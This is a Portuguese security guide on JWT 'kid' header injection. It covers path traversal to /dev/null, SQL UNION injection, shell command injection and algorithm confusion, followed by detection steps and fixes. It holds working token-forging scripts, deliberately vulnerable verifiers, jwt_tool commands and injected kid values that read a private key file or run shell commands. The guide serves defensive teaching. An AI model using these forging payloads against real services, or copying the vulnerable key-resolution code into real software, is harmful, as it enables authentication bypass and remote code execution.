---
title: Injeção do Parâmetro de Cabeçalho "kid" em JWT
description: Um guia para desenvolvedores sobre a falha de injeção do parâmetro de cabeçalho kid em JWT — como IDs de chave controlados por atacante permitem path traversal, injeção de SQL, injeção de comandos e confusão de algoritmo para forjar tokens válidos, além de detecção e mitigação.
created: 2026-08-09
tags:
  - security
  - jwt
  - injection
  - authentication
  - web-security
  - cryptography
status: stable
---

# Injeção do Parâmetro de Cabeçalho "kid" em JWT

Um JSON Web Token (JWT) é um contêiner assinado e codificado em base64url com três partes: um **cabeçalho** (header), um **payload** e uma **assinatura**. O cabeçalho carrega metadados sobre o token — principalmente o algoritmo de assinatura (`alg`) e, opcionalmente, um **ID de chave** (`kid`). O parâmetro `kid` serve para informar ao verificador *qual* chave, dentre um conjunto de chaves, deve ser usada para conferir a assinatura.

O campo `kid` só funciona porque o servidor **confia nele como uma dica de busca**. Quando uma aplicação passa um `kid` controlado por atacante diretamente para um caminho do sistema de arquivos, uma consulta SQL ou um comando shell para obter a chave de verificação, o atacante consegue fazer o servidor usar material de chave escolhido pelo próprio atacante — e então forjar tokens que passam na verificação.

Esta página explica a vulnerabilidade, percorre código de exploit real e apresenta correções concretas.

---

## Visão Geral

| Atributo | Detalhe |
|---|---|
| **Causa raiz** | Valor de cabeçalho `kid` não validado usado para resolver ou buscar a chave de verificação |
| **Impacto** | Bypass total da autenticação, escalonamento de privilégios, divulgação de chaves, execução remota de código (via injeção de comandos) |
| **CWEs principais** | [CWE-347](https://cwe.mitre.org/data/definitions/347.html) Improper Verification of Cryptographic Signature, [CWE-73](https://cwe.mitre.org/data/definitions/73.html) Path Traversal, [CWE-89](https://cwe.mitre.org/data/definitions/89.html) SQL Injection, [CWE-78](https://cwe.mitre.org/data/definitions/78.html) OS Command Injection |
| **Severidade** | Alta a Crítica |
| **Onde o bug vive** | Código de integração da aplicação que resolve chaves — a biblioteca JWT em si normalmente não resolve `kid` para você |
| **Primeira documentação ampla** | Por volta de 2015–2016 junto com pesquisas sobre confusão de `alg` (ex.: "Critical vulnerabilities in JSON Web Token libraries", de Tim McLean) |

---

## O que é `kid` e por que é perigoso

Em [RFC 7515 (§4.1.4)](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4), `kid` é uma "dica" que identifica qual chave foi usada para proteger o JWS. Um cabeçalho típico tem a seguinte forma:

```json
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "key-2025-01"
}
```

O token é transmitido como três segmentos base64url separados por pontos:

```
 ┌───────────── Header ──────────────┐ ┌────────── Payload ──────────┐ ┌───── Signature ─────┐
 │ {                                 │ │ {                           │ │                     │
 │   "alg": "HS256",                 │ │   "sub":  "admin",          │ │ HMAC-SHA256(        │
 │   "typ": "JWT",                   │ │   "role": "admin",          │ │   header.payload,   │
 │   "kid": "<attacker-controlled>"  │ │   "iat":  1754697600        │ │   <resolved key>    │
 │ }                                 │ │ }                           │ │ )                   │
 └───────────────────────────────────┘ └─────────────────────────────┘ └─────────────────────┘
 eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiJhZG1pbiJ9.4t2s9...
```

Dois fatos tornam isso interessante para atacantes:

1. **O cabeçalho não é assinado por ninguém.** O cabeçalho é lido *antes* da verificação da assinatura, portanto o atacante pode definir `kid` para qualquer string — separadores de caminho, espaços, aspas simples, metacaracteres de shell. A codificação base64url não restringe de forma alguma o conteúdo JSON decodificado.
2. **O servidor age com base em `kid` antes de saber se o token é legítimo.** A busca da chave acontece primeiro; a verificação acontece depois.

O bug não está nas bibliotecas JWT. Bibliotecas como `jsonwebtoken` (Node.js), `PyJWT` e `jjwt` esperam que *você* forneça a chave correta. A vulnerabilidade aparece no código que mapeia `kid` para uma chave.

---

## Por que isso importa

- **Bypass total da autenticação.** Um atacante apresenta um token autoassinado que o servidor aceita como uma sessão válida para `admin`, `root` ou qualquer outra identidade.
- **Nenhuma interação com o usuário é necessária.** O ataque é totalmente offline depois que o atacante sabe (ou consegue adivinhar) como as chaves são resolvidas.
- **Divulgação de material de chave.** Path traversal e injeção de comandos podem ler chaves privadas (`/etc/ssl/private/...`, segredos da aplicação) do servidor.
- **Combinado com confusão de `alg`.** Até um servidor que usa chaves RSA assimétricas pode ser rebaixado para HMAC simétrico, com a chave *pública* usada como segredo HMAC.
- **Silencioso nos logs.** Falhas e sucessos de verificação parecem idênticos ao tráfego normal; não há segundo fator ou anomalia a menos que você adicione um.

---

## Anatomia do Ataque

O ataque sempre segue o mesmo formato:

```
 Attacker
   │
   │ 1. Forge JWT: set a malicious kid and an HS256 (or downgraded) alg,
   │    then sign with the key material the server will derive.
   ▼
┌───────────────────────────────┐
│ Header                        │
│ {                             │
│   "alg": "HS256",             │
│   "kid": "../../../../dev/    │
│           null"               │   ← path traversal
│ }                             │
└───────────────────────────────┘
   │
   │ 2. Server resolves verification key using kid
   ▼
┌───────────────────────────────┐
│ Key resolution                │
│ fs.readFileSync("keys/" +     │
│                kid)           │
│   → reads /dev/null (empty)   │
└───────────────────────────────┘
   │
   │ 3. Signature checked with derived key
   ▼
┌───────────────────────────────┐
│ HMAC-SHA256(token, "")  ✓     │
└───────────────────────────────┘
   │
   │ 4. Token accepted → authenticated as admin
   ▼
 Authentication bypass
```

Concretamente, as etapas que um atacante executa:

1. Obtenha *qualquer* token do alvo (ou apenas decodifique o formato público do JWT — o formato do cabeçalho é documentado).
2. Crie um novo cabeçalho com um `kid` malicioso e, normalmente, `"alg": "HS256"`.
3. Assine o token com o segredo que o servidor irá derivar:
   - string vazia quando `kid` aponta para `/dev/null`,
   - os bytes de um arquivo de chave pública ao explorar confusão de `alg`,
   - uma string escolhida pelo atacante quando `kid` injeta um `UNION SELECT` no SQL,
   - a saída de um comando shell quando o servidor executa `kid`.
4. Envie o token. O servidor resolve a chave usando o `kid` malicioso, verifica a assinatura contra essa chave derivada e aceita o token.

---

## Variantes do Ataque

### 1. Path Traversal → Forja de Chave Vazia (`/dev/null`)

A variante mais famosa. O servidor monta um caminho no sistema de arquivos a partir de `kid`:

```javascript
// VULNERABLE: kid is concatenated into a filesystem path.
const fs = require('fs');
const KEY_DIR = '/opt/app/keys';

function resolveKey(kid) {
  return fs.readFileSync(KEY_DIR + '/' + kid);
}
```

Um atacante envia:

```
kid = "../../../../../../dev/null"
```

O servidor resolve `/opt/app/keys/../../../../../../dev/null` → `/dev/null`, lê um **arquivo vazio** e usa um **segredo HMAC vazio** para verificar a assinatura. Assinar com uma chave vazia é trivial:

```python
#!/usr/bin/env python3
"""Forge a JWT for the /dev/null empty-key attack."""
import base64
import hashlib
import hmac
import json


def b64url(data: bytes) -> bytes:
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def forge(kid: str, claims: dict, secret: bytes) -> str:
    header = {"alg": "HS256", "typ": "JWT", "kid": kid}
    signing_input = (
        b64url(json.dumps(header).encode())
        + b"."
        + b64url(json.dumps(claims).encode())
    )
    sig = b64url(hmac.new(secret, signing_input, hashlib.sha256).digest())
    return (signing_input + b"." + sig).decode()


if __name__ == "__main__":
    token = forge(
        kid="../../../../../../dev/null",
        claims={"sub": "admin", "role": "admin", "iat": 1754697600},
        secret=b"",  # /dev/null is empty; HMAC with an empty key
    )
    print(token)
```

Observações:

- `path.join()` / `path.resolve()` **não** salvam você quando o caminho base é absoluto. A normalização colapsa os segmentos `..` até a raiz do sistema de arquivos, portanto `path.join('/opt/app/keys', '../../../../dev/null')` ainda alcança `/dev/null`. Apenas uma verificação explícita de contenção corrige isso.
- Qualquer conteúdo de *arquivo conhecido* pode ser usado da mesma forma, não apenas um arquivo vazio. Se o atacante conseguir prever ou obter os bytes do arquivo, esses bytes se tornam o segredo HMAC. Arquivos PEM são um alvo comum porque são públicos.

### 2. Injeção de SQL → Segredo Escolhido pelo Atacante

Algumas aplicações armazenam material de chave em um banco de dados e o consultam por `kid`:

```python
# VULNERABLE: kid is interpolated into a SQL statement.
import sqlite3

DB = "keys.db"

def resolve_key(kid):
    conn = sqlite3.connect(DB)
    cur = conn.cursor()
    cur.execute(f"SELECT key_material FROM keys WHERE kid = '{kid}'")
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

Um atacante envia:

```
kid = "' UNION SELECT 'attacker-supplied-secret' -- "
```

O servidor executa:

```sql
SELECT key_material FROM keys WHERE kid = '' UNION SELECT 'attacker-supplied-secret' -- '
```

A consulta retorna o literal do atacante como material de chave, e o atacante assina com ele:

```python
import jwt

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    "attacker-supplied-secret",          # returned by the injected UNION SELECT
    algorithm="HS256",
    headers={"kid": "' UNION SELECT 'attacker-supplied-secret' -- "},
)
```

Observações:

- A sintaxe exata de aspas e comentários varia conforme o banco de dados (`-- ` funciona em SQLite, PostgreSQL, MySQL; `/*` também funciona em MySQL). Teste contra o dialeto do alvo.
- A correção é a mesma de qualquer injeção de SQL: consultas parametrizadas, nunca interpolação de strings.

### 3. Injeção de Comandos → RCE / Leitura Arbitrária de Arquivos

Se o servidor invoca um shell para obter um arquivo de chave:

```javascript
// VULNERABLE: kid is interpolated into a shell command.
const { execSync } = require('child_process');

function resolveKey(kid) {
  const output = execSync(`cat /opt/app/keys/${kid}`).toString();
  return output.trim();
}
```

Um atacante pode sair do caminho e executar comandos arbitrários:

```
kid = "; whoami #"
```

O servidor executa:

```sh
cat /opt/app/keys/; whoami #
```

`cat` falha no caminho inválido, `whoami` imprime a saída, e o atacante obtém uma primitiva de execução de comandos. Melhor ainda, um atacante pode ler o material de chave privada do servidor:

```
kid = "; cat /etc/ssl/private/keys.db #"
```

Observações:

- A injeção de comandos aqui costuma ser demonstrada para **execução remota de código** ou **divulgação de arquivos**; é uma primitiva mais forte do que apenas a forja de assinatura.
- Metacaracteres de shell sobrevivem à codificação base64url, portanto `;`, `$`, `` ` ``, `&`, `|` e `#` chegam intactos no cabeçalho decodificado.

### 4. Confusão de Algoritmo (`kid` + `alg`)

O ataque de `kid` frequentemente se combina com a clássica fraqueza de **confusão de algoritmo**: o servidor normalmente verifica com uma chave pública RSA, mas a chamada de verificação permite `HS256` por engano. O atacante define `kid` como o nome de um arquivo de chave *pública* e assina com os *bytes* da chave pública como segredo HMAC.

```javascript
// VULNERABLE: asymmetric key file loaded into a symmetric algorithm.
const jwt = require('jsonwebtoken');
const fs = require('fs');

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });
  // Public key file selected by kid...
  const key = fs.readFileSync('/opt/app/keys/' + header.kid + '.pem');
  // ...and HS256 is allowed alongside RS256 — the confusion.
  return jwt.verify(token, key, { algorithms: ['RS256', 'HS256'] });
}
```

Ataque:

```python
import jwt

# RSA public keys are, by design, public. The attacker can read them.
public_key = open("public.pem", "rb").read()

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    public_key,               # public key bytes used as an HMAC secret
    algorithm="HS256",
    headers={"kid": "public"},  # resolves to public.pem on the server
)
```

O servidor carrega `public.pem`, interpreta os bytes PEM como um segredo HMAC e — porque `HS256` está na lista de algoritmos permitidos — verifica o token do atacante. Essa classe exata de bug foi documentada em 2015 por Tim McLean e encontrada em várias bibliotecas JWT populares.

---

## Um Servidor Vulnerável Completo (Path Traversal)

Para reproduzir o ataque localmente, este é o verificador mínimo quebrado:

```javascript
// server.js — DO NOT USE. Deliberately vulnerable JWT verifier.
const express = require('express');
const fs = require('fs');
const path = require('path');
const jwt = require('jsonwebtoken');

const app = express();
app.use(express.json());

const KEY_DIR = path.join(__dirname, 'keys');

function resolveKey(kid) {
  // VULNERABLE: kid is concatenated into a filesystem path.
  return fs.readFileSync(KEY_DIR + '/' + kid);
}

app.post('/api/session', (req, res) => {
  const token = req.body.token;
  const header = jwt.decode(token, { complete: true }).header;

  try {
    const secret = resolveKey(header.kid);
    const payload = jwt.verify(token, secret, { algorithms: ['HS256'] });
    res.json({ ok: true, user: payload.sub, role: payload.role });
  } catch (err) {
    res.status(401).json({ ok: false, error: 'invalid token' });
  }
});

app.listen(3000);
```

Explorando:

```bash
# 1. Start the server with a keys/ directory containing some key file.
mkdir -p keys && echo "legacy-secret" > keys/legacy.pem
node server.js &

# 2. Capture any existing token (or craft a dummy one), then tamper:
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""

# 3. Present the forged token:
curl -X POST http://localhost:3000/api/session \
  -H 'Content-Type: application/json' \
  -d '{"token":"<forged-jwt>"}'
```

Se `keys/` fica ao lado do servidor, o caminho `keys/../../../../../../dev/null` sobe para fora do diretório do projeto e cai em `/dev/null`. O servidor lê zero bytes, e a assinatura HMAC com string vazia corresponde.

---

## Detecção e Testes

### Testes Manuais

1. Decodifique um token e inspecione o cabeçalho: o servidor ecoa ou aceita um `kid` arbitrário?
2. Envie um token com cada um destes valores de `kid` e observe o comportamento:
   - `../../../../../../etc/passwd` — path traversal (observe atrasos, erros ou mudança no resultado da verificação),
   - `' UNION SELECT 'pwned' -- ` — injeção de SQL (assine com `pwned`),
   - `; sleep 5 #` — injeção de comandos (observe um atraso de 5 segundos),
   - um nome de arquivo de chave pública conhecido combinado com `alg: HS256` — confusão de algoritmo.
3. Uma resposta 200 com claims escolhidas pelo atacante é um bypass confirmado.

### Ferramentas

**jwt_tool** — Ecossistema: Python 3.x / CLI. Ele automatiza a adulteração de cabeçalho e a re-assinatura:

```bash
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool
python3 -m pip install -r requirements.txt
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""
```

Outras opções: a extensão **JWT Editor** do Burp Suite e o lab **JWT authentication bypass via `kid` header path traversal** da PortSwigger na Web Security Academy.

### Análise Estática

Procure no código por `kid` fluindo para sinks perigosos:

```bash
grep -RniE --include='*.js' --include='*.py' --include='*.java' 'kid' . \
  | grep -iE 'readfile|createquer|execute|exec|spawn|query'
```

Qualquer ocorrência em que `kid` é concatenado a um caminho, uma string SQL ou um comando shell é um achado. Observe que `path.join` e `path.resolve` *não* são automaticamente seguros quando o caminho base é absoluto.

---

## Correções e Mitigações

### 1. Registry / Allowlist (Preferido)

Nunca resolva chaves dinamicamente a partir de entrada do atacante. Mantenha um mapa explícito de `kid` → objeto de chave, em que `kid` é um identificador opaco escolhido pelo servidor:

```javascript
const jwt = require('jsonwebtoken');
const fs = require('fs');

// The ONLY place keys are resolved from.
// kid values are opaque strings chosen by the server, not by the client.
const keyRegistry = new Map([
  ['key-2025-01', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-01.pem') }],
  ['key-2025-02', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-02.pem') }],
]);

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });

  const entry = keyRegistry.get(header.kid);
  if (!entry) {
    throw new Error('Unknown key id');
  }
  if (entry.alg !== header.alg) {
    throw new Error('Algorithm mismatch for key id');
  }

  return jwt.verify(token, entry.key, { algorithms: [entry.alg] });
}
```

O mapa é o contrato: `kid` desconhecido → rejeitar. Nenhum sistema de arquivos, SQL ou shell é envolvido.

### 2. Consultas Parametrizadas (Se um Banco de Dados For Inevitável)

Se você realmente precisa armazenar material de chave em um banco de dados, no mínimo use consultas parametrizadas:

```python
import sqlite3

def resolve_key(kid):
    conn = sqlite3.connect("keys.db")
    cur = conn.cursor()
    # SAFE: kid is bound as data, never parsed as SQL syntax.
    cur.execute("SELECT key_material FROM keys WHERE kid = ?", (kid,))
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

A parametrização corrige a injeção, mas **não** corrige o problema de confiança: um atacante ainda pode enumerar IDs válidos. Combine-a com o padrão de registry — armazene apenas IDs opacos emitidos pelo servidor e trate qualquer ID desconhecido como erro.

### 3. Validação de Entrada Como Defesa em Profundidade

Valide `kid` *antes* de qualquer busca, mesmo com uma allowlist:

```python
import re

KID_RE = re.compile(r"^[a-zA-Z0-9-]{1,64}$")

def resolve_key(kid):
    if not KID_RE.fullmatch(kid or ""):
        raise ValueError("invalid kid")
    # ...lookup in registry / parameterized query...
```

A validação de formato por si só não é uma correção completa (um UUID em formato válido ainda pode nomear uma linha sensível), mas elimina totalmente as variantes de path traversal e injeção de comandos e é barata de adicionar.

### 4. Fixar Algoritmos

- Armazene o algoritmo esperado junto de cada chave e rejeite incompatibilidades (veja o exemplo de registry acima).
- Nunca inclua `HS256` na lista de permitidos para um verificador com chave assimétrica. O array `algorithms` é um controle de segurança, não um recurso de conveniência.
- Rejeite ambiguidade: se uma entrada de chave diz `RS256`, um token que declara `alg: HS256` para esse `kid` deve falhar.

### 5. Distribuição de Chaves Mais Segura (JWKS)

Se você precisa de rotação de chaves sem novos deploys, sirva as chaves a partir de um endpoint JWKS e busque-as com um cliente endurecido:

```javascript
const jwksClient = require('jwks-rsa');

const client = jwksClient({
  jwksUri: 'https://auth.example.com/.well-known/jwks.json', // hardcoded, trusted
});

function getKey(header, callback) {
  // client does NOT accept an arbitrary URL from the token header.
  client.getSigningKey(header.kid, (err, key) => {
    callback(err, key.getPublicKey());
  });
}

jwt.verify(token, getKey, { algorithms: ['RS256'] });
```

Codifique o `jwksUri` de forma fixa; nunca confie no cabeçalho `jku`; use TLS; e fixe `algorithms: ['RS256']` (ou seu conjunto assimétrico pretendido).

### 6. Verifique o Conjunto Completo de Claims

O tratamento de chaves é apenas metade da segurança de JWT. Sempre valide `exp`, `nbf`, `iss` e `aud` após a verificação da assinatura, e use a validação embutida da biblioteca em vez de implementar verificações manualmente.

---

## Compensações

| Abordagem | Segurança | Custo operacional | Observações |
|---|---|---|---|
| Registry / allowlist estático | Melhor | Baixo | Etapa manual na rotação de chaves; o conjunto de `kid` é versionado com o aplicativo |
| Consulta em banco de dados (parametrizada) | Boa | Médio | Adiciona uma dependência de banco de dados ao caminho de autenticação; ainda precisa de IDs opacos emitidos pelo servidor |
| Apenas validação de formato | Fraca por si só | Baixo | Impede variantes de path/command; não impede SQLi ou enumeração de IDs |
| Endpoint JWKS | Média–Boa | Médio–Alto | Permite rotação sem novos deploys; atenção à superfície `jku`/SSRF, cache e fixação de algoritmo |
| HMAC de segredo compartilhado (HS*) | Ruim para múltiplas partes | Baixo | Todo detentor do segredo pode cunhar tokens; prefira algoritmos assimétricos |

A abordagem de registry custa uma alteração de configuração de deploy na rotação. O compromisso pragmático para a maioria dos sistemas: **uma allowlist de valores de `kid`** armazenada na configuração, cada um mapeado para uma referência de chave — para que `kid` nunca toque um caminho do sistema de arquivos, uma instrução SQL ou um comando shell.

---

## Lista de Verificação de Boas Práticas

- [ ] Trate o **cabeçalho JWT inteiro** como entrada não confiável — incluindo `kid`, `jku`, `jwk`, `x5u`, `x5c`.
- [ ] Nunca concatene `kid` em um caminho do sistema de arquivos, string SQL, comando shell ou URL.
- [ ] Resolva chaves apenas a partir de um registry no lado do servidor, indexado por IDs opacos emitidos pelo servidor.
- [ ] Rejeite valores de `kid` desconhecidos em vez de cair em uma chave padrão.
- [ ] Valide o formato de `kid` (ex.: UUID ou `^[A-Za-z0-9-]{1,64}$`) como defesa em profundidade.
- [ ] Fixe o algoritmo por chave; nunca permita algoritmos simétricos para chaves assimétricas.
- [ ] Valide `exp`, `nbf`, `iss` e `aud` após a verificação da assinatura.
- [ ] Use algoritmos assimétricos (`RS256`, `ES256`, `EdDSA`) para qualquer cenário com múltiplas partes; mantenha segredos HMAC com alta entropia e rotacionados se HS* for realmente necessário.
- [ ] Adicione monitoramento para falhas repetidas de verificação e valores inesperados de `kid`.

---

## Ataques Relacionados a Parâmetros de Cabeçalho

`kid` não é o único parâmetro de cabeçalho que pode ser usado como arma:

| Cabeçalho | Ataque | Observações |
|---|---|---|
| `kid` | Path traversal, SQLi, injeção de comandos, confusão de algoritmo | Abordado nesta página |
| `jku` | SSRF / busca de JWKS hospedado pelo atacante | Valide a URL contra uma allowlist; nunca busque URLs arbitrárias |
| `jwk` | Chave do atacante embutida | Rejeite chaves dentro do token, a menos que a aplicação realmente precise delas |
| `x5u` / `x5c` | Cadeia X.509 fornecida pelo atacante / SSRF | Fixe as CAs e valide a cadeia de certificados contra uma raiz confiável |
| `alg` | Confusão de algoritmo / `none` | Sempre passe uma allowlist explícita de `algorithms` |

---

## Referências

- RFC 7515 — JSON Web Signature (JWS): [definição de `kid`](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4)
- Tim McLean, [Critical vulnerabilities in JSON Web Token libraries](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/) (2015)
- OWASP, [JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- PortSwigger Web Security Academy, [JWT attacks](https://portswigger.net/web-security/jwt) — inclui o lab de path traversal via `kid`
- ticarpi, [jwt_tool](https://github.com/ticarpi/jwt_tool) — kit de testes para JWT

---

## Resumo

A injeção do parâmetro de cabeçalho `kid` em JWT é uma falha de autenticação de alta severidade causada por código que trata um campo de cabeçalho controlado por atacante como uma primitiva confiável de seleção de chave. Qualquer coisa que ele alimente — um caminho do sistema de arquivos, uma cláusula SQL WHERE, um comando shell ou uma decisão de algoritmo — torna-se uma primitiva de forja. A correção é simples de enunciar e barata de implementar: **mantenha `kid` totalmente fora de caminhos, instruções e comandos, e resolva chaves apenas a partir de um registry no lado do servidor com algoritmos fixados.**